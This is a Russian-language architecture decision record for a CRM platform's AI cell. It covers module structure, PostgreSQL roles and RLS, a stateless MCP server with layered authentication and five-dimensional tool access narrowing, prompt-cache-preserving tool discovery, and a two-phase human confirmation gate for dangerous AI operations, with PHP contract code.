# Книга архитектурных решений Кластера 07 — AI-клетка, Федеративный `McpHub`, HITL, 152-ФЗ PII и `KnowKit` RAG (`decisions/07-ai-mcp-hitl-pii-and-rag.md`)

> **Статус:** **ЗАМОРОЖЕНО КОНСИЛИУМОМ (`plan-new/DECISIONS.md`).**
> **Охват:** `ADR-N30`, `ADR-N31`, `ADR-N32`, `ADR-N33` (клетка `apps/ai` и связанные контракты в `apps/central`, `apps/files`, `apps/messenger`, `apps/feed`).
> **Базовые источники:** `plan-new/DECISIONS.md` (единый верховный источник истины) и синтез `plan-new/artifacts/08-synthesis-ai-mcp-axioma-packages.md`. Во всех точках расхождения синтеза с Конституцией (`CF-01..CF-22`) применены каноны `plan-new/DECISIONS.md`.

---

## 0. Целевая топология клетки `apps/ai` и распределение 166 таблиц

### 0.1. Исходный дефицит (Baseline Audit)
1. На диске `apps/ai` — каркас на 2 534 LOC, `apps/ai/routes/api.php` — пустая заглушка из 5 строк (`0` маршрутов `/mcp` и `/.well-known/oauth-protected-resource`); модули `McpHub`, `KnowledgeRag`, `OfficeAiBridge` отсутствуют физически; 7 пакетов `agentools/*` и 9 пакетов `knowkit/*` имеют `0` обращений в prod-коде `apps/ai`.
2. В `apps/ai/composer.json` отсутствуют PSR-4 маппинги целевых модулей при включённом `extra.laravel.dont-discover: ["*"]` (инвариант `S21`).
3. Две миграции (`2026_07_01_000001_*` и `2026_07_01_000002_*`) проверяют имя БД регуляркой `^acc_[0-9a-f]+$` и падают при сборке Golden Template `template_flexcrm_vN`; миграция `000002` ссылается на несуществующий в `config/database.php` коннект `tenant_ai_pxm`. На `HEAD = 47ff495` присутствуют два конфликтующих `CREATE TABLE ai.ai_catalog_mounts` (`2026_07_06` и `2026_12_01`, закрыто через `CF-21` / `ADR-N34`).
4. Два ошибочных файла стирания данных `KnowKit` (`PgErasureContent` / стирание контента) размещены в `apps/feed` и напрямую импортируют `Messenger\Infrastructure\Erasure`, а `agentools/sdk` ошибочно подключён в `apps/files/composer.json`.

### 0.2. Каноническая модульная структура `apps/ai` (`ADR-N07`, `ADR-N08`, `CF-02`, `CF-03`)
Согласно канону двухуровневой раскладки (`modules/<cell>/<Module>/src/{Domain,Application,Infrastructure,Presentation}`, PSR-4 `FlexCrm\Modules\<Module>\`, Composer `flexcrm/mod-<kebab-slug>`, в `apps/ai/composer.json` — `flexcrm/app-ai`, локальный PSR-4 `App\`), клетка собирается из 5 продуктовых модулей и общего слоя `Shared`:
- `FlexCrm\Modules\AiShared\` (`../../modules/ai/Shared/src/`, примитивы транзакций, GUC `flexcrm.*`, `TenantMigrationGuard` / `FlexTenantMigration`).
- `FlexCrm\Modules\McpHub\` (`../../modules/ai/McpHub/src/`, `flexcrm/mod-mcp-hub`) — `StatelessMcpServer` (`POST /mcp`), 5D-авторизация, Progressive Discovery, 152-ФЗ PII Gateway (`ai.ai_pii_map` + `StreamingPiiDemasker`), `WireOperationMcpExecutor`.
- `FlexCrm\Modules\AgentRuntime\` (`../../modules/ai/AgentRuntime/src/`, `flexcrm/mod-agent-runtime`) — цикл `AgenTools` в воркерах `ai-agent-turns`, 2-фазный HITL `ConfirmationGate`, финансовый CAS-барьер `ControLlmWireMeteringAdapter`, транспорт в Rust-сайдкар `AgentHub`.
- `FlexCrm\Modules\KnowledgeRag\` (`../../modules/ai/KnowledgeRag/src/`, `flexcrm/mod-knowledge-rag`) — `KnowKit` (`ai_knk`, `halfvec(1024)`), `catalog_mounts`, Zero-Lag Batch Wire ACL, `ai_knowkit_purge_subject`.
- `FlexCrm\Modules\OfficeAiBridge\` (`../../modules/ai/OfficeAiBridge/src/`, `flexcrm/mod-office-ai-bridge`) — интеграция `vaulter-ai` (Office Protocol v1), 4 runtime-барьера, `ai.v_ai_run_delegations`, доставка событий через Redis Streams → **Laravel Reverb** (`RealtimeBroker`).
- `FlexCrm\Modules\ExternalEgress\` (`../../modules/ai/ExternalEgress/src/`, `flexcrm/mod-external-egress`) — защищённый SSRF-шлюз `Proxyma` (`WebhookProxymaTransport`, схема `ai_pxm`).

```json
{
  "name": "flexcrm/app-ai",
  "autoload": {
    "psr-4": {
      "App\\": "app/",
      "FlexCrm\\Modules\\AiShared\\": "../../modules/ai/Shared/src/",
      "FlexCrm\\Modules\\McpHub\\": "../../modules/ai/McpHub/src/",
      "FlexCrm\\Modules\\AgentRuntime\\": "../../modules/ai/AgentRuntime/src/",
      "FlexCrm\\Modules\\KnowledgeRag\\": "../../modules/ai/KnowledgeRag/src/",
      "FlexCrm\\Modules\\OfficeAiBridge\\": "../../modules/ai/OfficeAiBridge/src/",
      "FlexCrm\\Modules\\ExternalEgress\\": "../../modules/ai/ExternalEgress/src/"
    }
  },
  "extra": {
    "laravel": {
      "dont-discover": ["*"]
    }
  }
}
```

### 0.3. Карта 166 таблиц в 4 схемах `acc_<hex>` и ролевая модель PG 19 (`ADR-N07`, `CF-06`, `CF-07`, `CF-08`)
- **Роли кластера PG 19 (клетка `ai_gateway` из 33 фиксированных ролей кластера):** `ai_gateway_owner` (`NOLOGIN`), `ai_gateway_migrator`, `ai_gateway_maintenance`, `ai_gateway_runtime` (`LOGIN NOBYPASSRLS`), `ai_gateway_worker` (`LOGIN NOBYPASSRLS`). DDL исполняется через прямой коннект `tenant_direct`; HTTP/MCP-воркеры используют единый пул PgBouncer `tenant` (`pool_mode = transaction`) под `ai_gateway_runtime` (логический алиас `tenant_ai_pxm` направлен на тот же пул); фоновые воркеры — `tenant_worker` под `ai_gateway_worker`. Все SQL VIEW создаются с `WITH (security_invoker = true)`.
- **GUC-переменные и RLS-стандарт:** на старте каждой транзакции `packages/runtime` устанавливает канонические локальные GUC с префиксом `flexcrm.*` (`flexcrm.account_id`, `flexcrm.active_company_id`, `flexcrm.company_mode`, `flexcrm.visible_company_ids`, `flexcrm.actor_user_id`, `flexcrm.active_role_id`, `flexcrm.org_scope_ltree`). Все 166 таблиц в `acc_<hex>` защищены через `ENABLE + FORCE ROW LEVEL SECURITY` и **4 раздельные политики** (`FOR SELECT USING`, `FOR INSERT WITH CHECK`, `FOR UPDATE USING ... WITH CHECK`, `FOR DELETE USING`), генерируемые через `RlsPolicyBuilder` с некоррелированным `(SELECT nullif(current_setting('flexcrm.active_company_id', true), '')::uuid)` (`InitPlan`):
  - `ai` (**25 таблиц**): `ai_llm_dispatch_guards`, `ai_pii_map`, `ai_pii_erasure_journal` (append-only), `ai_rag_source_bindings`, `v_ai_run_delegations`, `ai_catalog_mounts` (консолидированная миграция по `CF-21`) + 20 таблиц `v_ai_*` (`vaulter-ai`).
  - `ai_agt` (**45 таблиц**): 33 таблицы ядра `AgenTools` (`action_journal` строго append-only), 8 таблиц `platform-chatom`, 4 таблицы `platform-knowledge`.
  - `ai_knk` (**64 таблицы**): источники, версии, дистилляты R0/R1/R2, чанки `halfvec(1024)` + GIN `tsvector`, `catalog_mounts`, кэши `CitationValidator` (`ai_gateway_runtime` имеет строго `SELECT`).
  - `ai_pxm` (**32 таблицы**): `pxm_*` SSRF-политики, очереди и квитанции вебхуков/ЭДО (`ai_gateway_runtime` — только `SELECT, INSERT`).
- **Вне `acc_<hex>`:** `cllm_*` + `trf_*` живут в `flexcrm_control` (схема `ai_metering` / `entitlements` клетки `apps/central`); 15 таблиц пула провайдеров и PAMWS-квот — в служебной БД сайдкара `AgentHub`.
- **Закон границ `VendorDomainPackages` (Deptrac 3.0+ `--fail-on-uncovered`):** любой прямой `use` пространств имён `.private-vendor/*` (`KnowKit\*`, `AgentTools\*`, `Proxyma\*`, `Vaulter\*`, `ControLlm\*`) разрешён **исключительно в `Infrastructure/` модуля-владельца** (`0` импортов в `Domain`, `Application`, `Contracts`). Внутренние контракты модулей носят **чистые ролевые имена без суффиксов `*Port`/`*Interface`** (`CF-04`).

---

## ADR-N30: Федеративный stateless `McpHub` (профиль `2026-03-26` + dual-handshake), Progressive Tool Discovery (8 meta-tools) и 5-мерное сужение доступа

### 1. Контекст и проблема
- `apps/ai` не имеет маршрутов `/mcp` и `/.well-known/oauth-protected-resource`, а клиенты в экосистеме работают по разным ревизиям спецификации MCP: stateful-опциональному Streamable HTTP (`2025-03-26` / `2025-11-25` с `initialize` и `Mcp-Session-Id`) и полностью stateless-спецификации `2026-07-28` (SEP-2567, SEP-2575, SEP-2322: отказ от `Mcp-Session-Id` и `initialize`, передача версии в `_meta`, метод `server/discover`, `resultType: complete`, `ttlMs`/`cacheScope`), тогда как пакет `knowkit/mcp-bridge` и SDK используют внутренний профиль `2026-03-26`.
- При росте платформы до 200–350+ инструментов (включая вертикали и федеративный `iFina` / `aifina`) передача всех JSON-схем в каждом запросе сжигает ~59K+ токенов на ход, а динамическая перестановка или расширение массива `tools[]` в OpenAI и Google Gemini инвалидирует префиксный / implicit prompt cache (вплоть до 0% попаданий).
- Доступ агента или внешнего MCP-клиента не может полагаться на «плоский» RBAC: у сотрудника в аккаунте может быть активна только одна роль (`|active_roles| = 1`), при этом тариф аккаунта, персональный `AppSeat` вертикали (без обхода даже для `company_owner`), allowlist токена/агента и строковый ACL целевой клетки должны пересекаться в реальном времени, с мгновенным отзывом прав посреди диалога (`mid-session revocation`).
- Точечные имена инструментов (`sales.move_deal_stage`, `flex.discover_tools`) несовместимы с ограничениями провайдеров (Claude/OpenAI/Gemini), а ручные `*McpTool` классы порождают рассинхрон с REST/Wire-операциями и `S13`.

### 2. Принятое решение и контракты

#### 2.1. Транспортный профиль `2026-03-26` и Dual-Handshake без состояния в PHP-FPM
1. **Маршруты `apps/ai/routes/api.php`:**
   - `GET /.well-known/oauth-protected-resource` → `OAuthProtectedResourceMetadataController` (RFC 9728).
   - `POST /mcp` → `[McpStreamableHttpController::class, 'handlePost']` поверх `KnowKit\McpBridge\Server\StatelessMcpServer` (профиль `2026-03-26`, маршрутизирующие заголовки `Mcp-Method` / `Mcp-Name`, поля кэша `ttlMs` / `cacheScope`).
   - `GET /mcp` → `[McpStreamableHttpController::class, 'rejectGetWith405']` (жёсткий запрет блокирующих SSE-стримов в пуле PHP-FPM).
2. **Dual-Handshake (`2025-11-25` / `2026-03-26` / `2026-07-28`):** `McpStreamableHttpController` принимает и `initialize` (для клиентов `2025-11-25` / `2026-03-26`), и `server/discover` + `_meta` (для клиентов `2026-07-28`) поверх единого stateless-ядра без создания серверного состояния по `Mcp-Session-Id` в памяти PHP-FPM.
3. **Тройная аутентификация и защита транспорта (`FlexMcpScopeAuthenticator`):**
   - **DNS Rebinding:** валидация `Origin` через `Uri\Rfc3986\Uri` по белому списку → иначе `403 Forbidden` (`McpForbiddenOriginException`).
   - **OAuth 2.1 Section 5:** запрет `access_token` в query string.
   - **Три типа креденшалов (до чтения `params.arguments`):**
     1. `FlexCrm-Assertion` (в переходное N−1 окно — также `X-Flex-Assertion`): внутренний токен `payloadB64.sigB64`, подписанный Ed25519 ключом `apps/central` (`sodium_crypto_sign_verify_detached`), с проверкой `exp` и строгим равенством `aud === canonicalMcpResourceUri` (`https://ai.flexcrm.ru/mcp`).
     2. `Authorization: Bearer fpat_v1_*`: тенантный PAT, проверяемый по Wire через `CentralIdentityWire::verifyPersonalAccessToken`.
     3. `Authorization: Bearer <token>`: внешний OAuth 2.1 токен с обязательной проверкой RFC 8707 `resource`/`aud === canonicalMcpResourceUri` (запрет Token Passthrough). При отсутствии токена или нехватке scope возвращается `401`/`403` с `WWW-Authenticate: Bearer error="insufficient_scope", scope="...", resource_metadata="https://ai.flexcrm.ru/.well-known/oauth-protected-resource"` (Step-Up Authorization Flow).

#### 2.2. Канон именования и автогенерация из `packages/sdk` (`CF-09`, `CF-22`, `ADR-N02`, `ADR-N03`)
- Любое имя MCP-инструмента строго соответствует регулярному выражению:
  `^(?!mcp__)[a-z][a-z0-9_]{2,63}$` (`<domain>_<verb>_<noun>`, `<= 64` символов, **0 точек**).
- Единственный источник истины в коде — декларативные атрибуты `#[Operation]`, `#[ExposeRest]`, `#[ExposeWire]`, `#[ExposeMcp]` из `packages/sdk` (`axiomasoft/flex-sdk`, `FlexCrm\Sdk\`, 0 I/O) непосредственно на классах сценариев `*Action::execute(...)` и `*Query::execute(...)`.
- Build-time компилятор `ManifestCompiler` (`packages/runtime`, артефакт `bootstrap/cache/flex_manifest.php` `~0.37 мс` в OPcache) валидирует схемы на `Boundary-Free & No-Float`, генерирует и подписывает Ed25519 артефакты `contracts/<cell>/mcp-tools.json` (контролируемые на N−1 совместимость гейтом `S13`), которые загружает `DynamicToolsetCatalog` в `apps/ai`.
- **Федеративный доступ `iFina` (`aifina`, `CF-22`):** технический slug `aifina` (слот `app:accounting`, `trust_tier: first_party_sibling`) **разблокирован** в `CanonicalToolRegistry`; его федеративные MCP-тулы видны и исполнимы строго при прохождении 5D-сужения (включая наличие активного слота `app:accounting` и персонального `AppSeat` сотрудника).

#### 2.3. 5-мерное сужение доступа (`5D Narrowing`) и мгновенный отзыв `policy_epoch`
Видимость и исполнимость инструмента $t$ определяется строгим пересечением 5 множеств (без `OR` и без обхода для `company_owner`):

$$\text{Allowed}(t) = D_1(\text{AccountTariff}) \cap D_2(\text{UserAppSeats}_{\text{actor}}) \cap D_3(\text{ActiveRole}_{\text{company, role}}) \cap D_4(\text{AgentAllowlist}) \cap D_5(\text{ResourceACL})$$

- **$D_1..D_4$** проверяются в `McpHub` до парсинга `params.arguments` и повторно в `WireOperationMcpExecutor::execute()`:
  - $D_1$: активный модульный слот тарифа в подписанном Ed25519 `EntitlementSnapshot v2` (`Tariffler`, локально по Redis за `< 0.3 мс`);
  - $D_2$: персональная битемпоральная лицензия сотрудника `requiredAppSeat` из `access.acc_app_seat_assignments` (напр., `app:construction`, `app:accounting`);
  - $D_3$: полномочия **строго одной** активной роли `activeRoleId` в `companyId` (любые wildcard `*`, `ai.*`, `.*` выбрасывают `\DomainException`);
  - $D_4$: белый список конкретного агента или OAuth/PAT-токена (`null` = без дополнительного сужения).
- **$D_5$ (`ResourceACL`)** проверяется транзакционно внутри целевой клетки через `OperationPipeline` + PG 19 `FORCE RLS` (при вызове по Wire `POST /internal/v1/<domain>/<resource>/<kebab-action>` с заголовками `FlexCrm-*` без `X-`, бюджетом caller `>= 201ms` / receiver `>= 151ms` и обязательной HMAC-подписью 4xx/5xx ответов).
- **Mid-session отзыв прав:** в Redis (`ai_state`) хранится монотонный счётчик `tenant:{account_id}:policy_epoch:{actor_id}`, входящий в криптографический отпечаток:
  `host_scope_hash = BLAKE2b_256(account_id | company_id | actor_id | active_role_id | sorted_csv(user_app_seats) | tariff_snapshot_id | policy_epoch)`.
  Отзыв `AppSeat` или смена `active_role_id` в `apps/central` инкрементирует `policy_epoch`: `DynamicToolsetCatalog` немедленно блокирует вызов тула отозванной вертикали, активные `ConfirmationGate` со старым `host_scope_hash` аннулируются, внешним клиентам уходит `notifications/tools/list_changed`, а во внутренний диалог добавляется `<scope_delta>` в хвост `messages` без пересборки системного префикса.

#### 2.4. Progressive Tool Discovery (8 Pinned Meta-Tools) и сохранение Prompt Cache
- **8 закреплённых мета-инструментов** (имена приведены к канону `CF-09` без точек; префикс конфигурируется хостом по `S17`):
  `flex_discover_tools`, `flex_describe_tool`, `flex_invoke_tool`, `flex_list_domains`, `flex_confirmation_status`, `knowkit_search`, `knowkit_disclose_evidence`, `office_protocol`.
- **Внешний `POST /mcp` (`tools/list`):** по умолчанию отдаёт 8 закреплённых мета-инструментов и сводку доменов `domainSummary`; при заголовке `X-Mcp-Catalog-Mode: full` — пагинация по `cursor` (`pageSize = 50`) для клиентов с собственной отложенной загрузкой.
- **Внутренний цикл `AgentRuntime → AgentHub` (`knowkit/context-compilers`, ~29 900 billed tok на 8 ходов / 320 тулов = −78% к монолиту):**
  - **Anthropic (Claude):** передаётся лексикографически отсортированный (`ksort`) массив $D_1 \cap D_2 \cap D_3 \cap D_4$, где 8 базовых тулов имеют `defer_loading: false` (с `cache_control: {"type": "ephemeral"}` на 8-м туле), остальные — `defer_loading: true`; `flex_discover_tools` возвращает блоки `{"type": "tool_reference", "tool_name": "..."}`.
  - **OpenAI / Google Gemini (2.5 / 4) / Grok:** массив `tools[]` **замораживается ровно на 8 базовых тулах на всю жизнь `AgentRun`** (чтобы не обнулять implicit cache Gemini и префикс OpenAI); в кэшируемый `developer`-блок кладётся однострочный индекс доступных доменов (~1 575 токенов), а найденные полные JSON-схемы подгружаются в хвост `messages` и вызываются через `flex_invoke_tool`.
- **Инвариант Boundary-Free & No-Float:** рекурсивный санитайзер отвергает ключи `['tenant_id', 'account_id', 'company_id', 'actor_id', 'active_role_id', 'scope', 'grants', 'host_scope_hash']` на любой глубине аргументов и запрещает `float` (суммы передаются только в целых минорных единицах или строковых decimal). Ошибки проецируются через `ProblemProjector` из `DomainProblem` в MCP `isError: true`.

#### 2.5. Ключевые контракты PHP 8.6 (`FlexCrm\Modules\McpHub\*`)

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\McpHub\Domain\Context;

final readonly class FlexMcpScopeContext
{
    /**
     * @param list<string>      $accountTariffFeatures D1: активные слоты из Ed25519 снапшота Tariffler
     * @param list<string>      $userAppSeats          D2: персональные места (напр. ['app:construction'])
     * @param list<string>      $activeRoleCapabilities D3: права СТРОГО ОДНОЙ роли activeRoleId в companyId
     * @param list<string>|null $agentAllowlist        D4: белый список тулов агента/токена (null = все из D1∩D2∩D3)
     */
    public function __construct(
        public string $accountId,
        public string $tenantDbName,
        public string $companyId,
        public string $actorId,
        public string $activeRoleId,
        public array $accountTariffFeatures,
        public array $userAppSeats,
        public array $activeRoleCapabilities,
        public ?array $agentAllowlist,
        public int $policyEpoch,
        public string $tariffSnapshotId,
        public string $hostScopeHash,
        public string $authTransport, // 'ed25519_assertion' | 'oauth21_bearer' | 'tenant_pat'
        public ?string $agentRunId = null,
        public string $runTaintLevel = 'TRUSTED_ACTOR',
    ) {
        foreach ($this->activeRoleCapabilities as $cap) {
            if ($cap === '*' || str_starts_with($cap, 'ai.*') || str_ends_with($cap, '.*')) {
                throw new \DomainException("Boundary violation: wildcard capability [{$cap}] is strictly forbidden.");
            }
        }
    }

    public function hasTariffFeature(string $feature): bool { return in_array($feature, $this->accountTariffFeatures, true); }
    public function hasAppSeat(?string $requiredSeat): bool { return $requiredSeat === null || in_array($requiredSeat, $this->userAppSeats, true); }
    public function hasCapability(string $capability): bool { return in_array($capability, $this->activeRoleCapabilities, true); }
    public function isAllowedByAgent(string $toolName): bool { return $this->agentAllowlist === null || in_array($toolName, $this->agentAllowlist, true); }
}
```

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\McpHub\Application\Catalog;

use KnowKit\McpBridge\Catalog\CanonicalToolRegistry;
use KnowKit\McpBridge\Catalog\McpToolCatalogLayer;
use FlexCrm\Modules\McpHub\Domain\Context\FlexMcpScopeContext;
use FlexCrm\Modules\McpHub\Domain\Exception\McpToolAccessDeniedException;
use FlexCrm\Modules\McpHub\Domain\Model\SignedToolDescriptor;

final readonly class DynamicToolsetCatalog implements McpToolCatalogLayer
{
    private const array PINNED_META_TOOLS = [
        'flex_discover_tools', 'flex_describe_tool', 'flex_invoke_tool', 'flex_list_domains',
        'flex_confirmation_status', 'knowkit_search', 'knowkit_disclose_evidence', 'office_protocol',
    ];

    private const array FORBIDDEN_BOUNDARY_KEYS = [
        'tenant_id', 'account_id', 'company_id', 'actor_id',
        'active_role_id', 'scope', 'grants', 'host_scope_hash',
    ];

    /** @param array<string, SignedToolDescriptor> $signedCatalog Верифицирован Ed25519 при старте */
    public function __construct(
        private CanonicalToolRegistry $canonicalRegistry,
        private array $signedCatalog,
    ) {}

    /** @return list<SignedToolDescriptor> */
    #[\NoDiscard]
    public function resolveEffectiveCatalog(FlexMcpScopeContext $ctx): array
    {
        $visible = [];
        foreach ($this->signedCatalog as $name => $tool) {
            if ($this->passesFourDimensions($tool, $ctx)) {
                $visible[$name] = $tool;
            }
        }
        ksort($visible, SORT_STRING);
        return array_values($visible);
    }

    public function assertExecutableAndSanitizeArgs(
        FlexMcpScopeContext $ctx,
        string $toolName,
        array $rawArgs,
    ): SignedToolDescriptor {
        $tool = $this->signedCatalog[$toolName] ?? null;
        if ($tool === null || !$this->passesFourDimensions($tool, $ctx)) {
            throw McpToolAccessDeniedException::forTool($toolName, $ctx->hasAppSeat($tool?->requiredAppSeat));
        }
        $this->assertBoundaryFreeRecursive($rawArgs, '$');
        return $tool;
    }

    private function passesFourDimensions(SignedToolDescriptor $tool, FlexMcpScopeContext $ctx): bool
    {
        if (in_array($tool->name, self::PINNED_META_TOOLS, true)) {
            return $ctx->isAllowedByAgent($tool->name);
        }
        return $ctx->hasTariffFeature($tool->requiredTariffFeature)
            && $ctx->hasAppSeat($tool->requiredAppSeat)
            && $ctx->hasCapability($tool->requiredCapability)
            && $ctx->isAllowedByAgent($tool->name);
    }

    /** @param array<int|string, mixed> $node */
    private function assertBoundaryFreeRecursive(array $node, string $path): void
    {
        foreach ($node as $key => $value) {
            if (is_string($key) && in_array(strtolower($key), self::FORBIDDEN_BOUNDARY_KEYS, true)) {
                throw new \InvalidArgumentException("Boundary-Free Violation: forbidden parameter [{$key}] at {$path}.");
            }
            if (is_float($value)) {
                throw new \InvalidArgumentException("Precision Violation: JSON float is forbidden at {$path}.{$key}.");
            }
            if (is_array($value)) {
                $this->assertBoundaryFreeRecursive($value, "{$path}.{$key}");
            }
        }
    }
}
```

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\McpHub\Application\Contracts;

use FlexCrm\Modules\McpHub\Domain\Context\FlexMcpScopeContext;
use Illuminate\Http\Request;

interface McpScopeAuthenticator
{
    #[\NoDiscard]
    public function authenticateHttpRequest(Request $request): FlexMcpScopeContext;
}

interface WireMcpDispatcher
{
    /** @param array<string, mixed> $arguments */
    #[\NoDiscard]
    public function dryRunOnCell(string $toolName, array $arguments, FlexMcpScopeContext $scope): array;

    /** @param array<string, mixed> $arguments */
    #[\NoDiscard]
    public function invokeOnCell(string $toolName, array $arguments, FlexMcpScopeContext $scope, ?string $idempotencyKey = null, ?int $expectedEntityVersion = null): array;
}
```
*(Реализации в `Infrastructure/`: `FlexMcpScopeAuthenticator implements \KnowKit\McpBridge\Auth\McpScopeAuthenticator`, `WireOperationMcpExecutor`.)*

### 3. Отвергнутые альтернативы
1. **Stateful MCP-сессии в памяти PHP-FPM (`Mcp-Session-Id` state) и `GET /mcp` SSE-стримы:** отвергнуто — PHP-FPM воркеры эфемерны и перерождаются; долгие `GET`-стримы исчерпывают пул воркеров. Заменено stateless-сервером с `405` на `GET /mcp` и dual-handshake.
2. **Монолитный `tools/list` из 320+ схем на каждом ходе или мутация `tools[]` в OpenAI/Gemini:** отвергнуто — потеря ~59K+ токенов на ход и обнуление prompt cache. Заменено 8 закреплёнными мета-тулами и разделением стратегий Anthropic (`defer_loading: true`) vs OpenAI/Gemini/Grok (замороженный `tools[]`).
3. **Точечные имена MCP (`sales.move_deal_stage`, `flex.discover_tools`, `flexcrm.tools.search`) и ручные `*McpTool` / статические JSON без компиляции из кода:** отвергнуто (`CF-09`, `ADR-N03`) — несовместимость с валидаторами провайдеров и рассинхрон с REST/Wire.
4. **Обход проверки `AppSeat` для `company_owner` или wildcard-права `ai.*`:** отвергнуто (`ADR-N16`, `ADR-N21`) — ломает биллинг по местам и принцип минимальных привилегий.
5. **Глобальный бан `aifina` в `CanonicalToolRegistry`:** отвергнуто (`CF-22`) — заменён на 5D-сужение по слоту `app:accounting` и личному `AppSeat`.

### 4. Тесты и CI-гейты
- **`KnowKitAclRagAndStatelessMcpSpiTest`:** проверка dual-handshake (`initialize` и `server/discover`), `GET /mcp` → `405`, валидации `Origin` (DNS Rebinding → `403`), Ed25519 `FlexCrm-Assertion` / `fpat_v1_*` / OAuth 2.1 RFC 8707 `aud` (запрет Token Passthrough и `access_token` в query), Step-Up `WWW-Authenticate` и `DynamicToolsetCatalog` (`0` точек в именах).
- **`CI-AI-04` (Mid-Session Revocation):** отзыв `AppSeat` или смена `activeRoleId` → синхронный инкремент `policy_epoch` → мгновенный блок вызова тула отозванной вертикали, `<scope_delta>` в хвост `messages` без сброса префиксного кэша, `notifications/tools/list_changed`.
- **`CI-AI-08` (Wildcard Ban):** подача `*`, `ai.*`, `sales.*` в `FlexMcpScopeContext` → детерминированный отказ (`\DomainException`).
- **`CI-AI-10` (Fuzzing Boundary-Free & No-Float):** фаззинг вложенных JSON-аргументов с `tenant_id`, `account_id`, `company_id`, `actor_id`, `active_role_id`, `scope`, `grants`, `host_scope_hash` и любыми `float` на произвольной глубине → отказ до обращения к клеткам.
- **Контур `S13` / `Gate 4`:** проверка `contracts/<cell>/mcp-tools.json` на Ed25519-подпись, regex `^(?!mcp__)[a-z][a-z0-9_]{2,63}$` и N−1 обратную совместимость, а также `0` прямых импортов `KnowKit\*` вне `Infrastructure/`.

---

## ADR-N31: Единый серверный 2-фазный шлюз подтверждения опасных действий (`ConfirmationGate`)

### 1. Контекст и проблема
- Опасные и мутирующие операции AI (массовые изменения, перевод стадий, внешняя отправка при повышенном taint, финансовые/договорные правки) не могут исполняться автономно или полагаться только на клиентский протокол MCP `elicitation/create` (`CF-19`).
- Между показом превью пользователю и нажатием кнопки «Подтвердить» могут измениться: права или активная роль аппрувера, его личный `AppSeat`, состояние целевой сущности в БД (race condition / lost update) или сами аргументы (подмена параметров при реплее).
- Кроме того, в PHP 8.6.0 вызов неаргументированного `trim()` вырезает `\f` (`0x0C`), что способно порождать рассогласование RFC 8785 JCS-хешей.

### 2. Принятое решение и контракты
Утверждается **единый серверный 2-фазный `ConfirmationGate` (`AgenTools`, модуль `FlexCrm\Modules\AgentRuntime` + вызов из `WireOperationMcpExecutor`)**, обслуживающий одновременно как MCP `elicitation` (возврат `InputRequiredResult`), так и веб/мобильный UI CRM (`POST /v1/confirmations/{gateId}/approve` и `POST /v1/confirmations/{gateId}/reject` в `ConfirmationApprovalController`).

1. **Фаза 1 — Dry-Run и выпуск одноразового билета (`TTL <= 300s`):**
   - `WireOperationMcpExecutor` вызывает `WireMcpDispatcher::dryRunOnCell(...)` на целевой клетке и получает `expected_entity_version` + `diffPreview`.
   - `IdempotencyCoordinator` вычисляет детерминированный ключ идемпотентности **`at1:`** как SHA-256 от канонического JSON по RFC 8785 (JCS) над `{account_id, company_id, tool, args, entity_id, expected_version}` (с жёстким запретом неаргументированного `trim()` до канонизации JCS: разрешён только явный `trim($v, " \n\r\t\v")`).
   - `ConfirmationService` создаёт запись гейта с:
     - `ttlSeconds: 300` (жёсткий потолок `<= 300s`);
     - `payloadJcsHash` (`at1:...`);
     - `actorId`, `activeRoleId`, `requiredCapability`, `requiredAppSeat`;
     - `hostScopeHash` (включающим `policy_epoch` и `app_seat_epoch`);
     - `expectedEntityVersion`;
     - флагом `taintEscalated` и `diffPreview`.
   - Внешнему MCP-клиенту возвращается `InputRequiredResult` (внутри `McpExecutionOutcome::confirmationRequired`); внутреннему UI доставляется карточка подтверждения с `gateId` и `payloadJcsHash`.

2. **Фаза 2 — Строгая живая авторизация аппрувера и идемпотентный коммит:**
   - При вызове `POST /v1/confirmations/{gateId}/approve` контроллер `ConfirmationApprovalController` собирает живой `FlexMcpScopeContext` **того пользователя, который нажал подтверждение** (`$approverLiveScope`).
   - `StrictHitlGateAuthorizer` (`implements FlexConfirmationAuthorizer`) проверяет:
     - `expires_at` не истёк (`TTL <= 300s`);
     - совпадение `(accountId, companyId)`;
     - `hash_equals($confirmation->payloadJcsHash, $submittedPayloadJcsHash)` (криптографическая привязка к неизменным аргументам);
     - отсутствие wildcard в `requiredCapability`;
     - наличие **лично у аппрувера в момент клика** живого тарифного слота $D_1$, **собственного персонального `AppSeat` $D_2$** и целевого capability в текущей `activeRoleId` $D_3$, а также актуальность эпох (`policy_epoch` / `host_scope_hash`);
     - при `taintEscalated === true` — обязательное наличие явного подтверждения `explicitTaintWarningAcknowledged === true`.
   - При коммите `FlexCommitAuthorizer`:
     - захватывает ключ идемпотентности `at1:...` в `IdempotencyCoordinator` на 24 часа (`86_400s`);
     - отправляет Wire-запрос в целевую клетку с `FlexCrm-Idempotency-Key: at1:...` и версией сущности (`FlexCrm-Expected-Entity-Version` / в переходное N−1 окно `X-Flex-Expected-Entity-Version`);
     - если запись была изменена конкурентно, клетка возвращает **`409 ERR_OCC_VERSION_DRIFT`**, билет не исполняется, а ключ `at1:` освобождается для безопасного пересоздания превью;
     - при успехе фиксируется неизменяемая append-only запись в `ai_agt.action_journal`.

#### Ключевые контракты PHP 8.6 (`FlexCrm\Modules\AgentRuntime\Domain\Contracts`)

```php
<?php

declare(strict_types=1);

namespace FlexCrm\Modules\AgentRuntime\Domain\Contracts;

use AgentTools\Platform\Core\Confirmation\PendingConfirmation;
use FlexCrm\Modules\McpHub\Domain\Context\FlexMcpScopeContext;

interface FlexConfirmationAuthorizer
{
    public function assertCanApprove(
        PendingConfirmation $confirmation,
        FlexMcpScopeContext $approverLiveScope,
        string $submittedPayloadJcsHash,
    ): void;
}

interface FlexCommitAuthorizer
{
    /** @return array<string, mixed> */
    #[\NoDiscard]
    public function authorizeAndCommit(
        PendingConfirmation $approvedConfirmation,
        FlexMcpScopeContext $approverLiveScope,
    ): array;
}
```

### 3. Отвергнутые альтернативы
1. **Только клиентский MCP `elicitation/create` без серверного `ConfirmationGate` (`CF-19`):** отвергнуто — внешний клиент не гарантирует сохранение `host_scope_hash`, привязку к JCS-хешу аргументов и личную проверку `AppSeat` аппрувера в момент клика.
2. **Аппрув на основании прав инициатора run-а (или без проверки собственного `AppSeat` аппрувера):** отвергнуто — позволяет cross-user эскалацию привилегий (пользователь без `AppSeat` или без `capability` подтверждает опасное действие от имени чужой сессии).
